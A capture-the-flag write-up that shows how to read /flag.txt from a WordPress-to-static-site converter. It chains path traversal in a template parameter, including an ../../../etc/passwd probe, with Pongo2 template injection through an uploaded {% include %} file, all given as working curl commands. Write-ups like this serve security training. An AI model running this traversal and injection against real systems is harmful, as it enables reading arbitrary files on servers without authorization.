## Challenge Description
>I wanted to convert my WordPress page into a static website, so I implemented a suitable tool... but can it protect /flag.txt?

>52.59.124.14:5001 

## Initial Reconnaissance

Starting with a basic request to the web application, we see it's a WordPress XML to static site converter. The page shows two main functionalities: uploading WordPress XML files and generating static sites using different templates (classic, modern, magazine).

```bash
curl http://52.59.124.14:5001
```

The application mentions it uses templates stored in `templates/` directory. The generate form has a template selector that submits to `/generate` endpoint. This immediately suggests potential for path traversal or template injection.

To understand what's happening under the hood, I tested the upload functionality with a simple file and intercepted the response:

```bash
curl -i -X POST -F "wordpress_xml=@test.html" -c cookies.txt http://52.59.124.14:5001/upload
```

The server returns a session cookie named `wp-session` which is base64-encoded. After uploading, I tried triggering an error by submitting an invalid template name to see if the error messages reveal any useful information:

```bash
curl -X POST -b cookies.txt -d "template=../../../etc/passwd" http://52.59.124.14:5001/generate
```

The error message was crucial: `Error loading Pongo2 template from templates/../../../etc/passwd.html`

This reveals three important things:
1. The backend uses **Pongo2** template engine (a Go implementation similar to Django templates)
2. The application appends `.html` to the template parameter
3. Path traversal isn't filtered - we can navigate outside the templates directory

Knowing it's Pongo2, I researched template injection payloads specific to this engine. Pongo2 uses Django-style syntax with `{% %}` tags for logic and `{{ }}` for variables. The `{% include %}` directive is particularly interesting as it can read arbitrary files.

I decoded the session cookie to understand the upload structure:

```python
import base64
cookie = "MTc3MDU4NDcyN3xEWDhFQVFMX2dBQUJFQUVRQUFCcl80QUFBZ1p6ZEhKcGJtY01CQUFDYVdRR2MzUnlhVzVuRENJQUlESXpOakV4TW1GalpqaGpNV1V5WlRjMk5qQXlZVE5qWldZMU4yVm1OR1kyQm5OMGNtbHVad3dQQUExMWNHeHZZV1JsWkY5bWFXeGxCbk4wY21sdVp3d09BQXh3WVhsc2IyRmtMbWgwYld3PXxSIyP24rH3jbJy2eH7NjC9lLtGG6YcPCe3g7TjEnixEw=="
decoded = base64.b64decode(cookie).decode('latin-1')
print(decoded)
# Output reveals: id=236112acf8c1e2e76602a3cef57ef4f6, uploaded_file=payload.html
```

The cookie contains the upload directory UUID and filename. This means uploaded files are stored at `uploads/<UUID>/<filename>`.

## Exploitation

The attack plan: upload a file containing Pongo2 template injection code with `.html` extension, then use path traversal to load it as a template.

Created `payload.html` with Pongo2 include directive:
```
{% include "/flag.txt" %}
```

Uploaded the malicious template:
```bash
curl -X POST -F "wordpress_xml=@payload.html" -c cookies.txt http://52.59.124.14:5001/upload
```

Extracted the UUID from the session cookie: `236112acf8c1e2e76602a3cef57ef4f6`

Triggered template injection by using path traversal to load our uploaded file:
```bash
curl -X POST -b cookies.txt -d "template=../uploads/236112acf8c1e2e76602a3cef57ef4f6/payload" \
  http://52.59.124.14:5001/generate
```

The server constructs the path `templates/../uploads/236112acf8c1e2e76602a3cef57ef4f6/payload.html`, loads it through Pongo2, executes the `{% include "/flag.txt" %}` directive, and returns:

>`ENO{PONGO2_T3MPl4T3_1NJ3cT1on_!s_Fun_To00!}`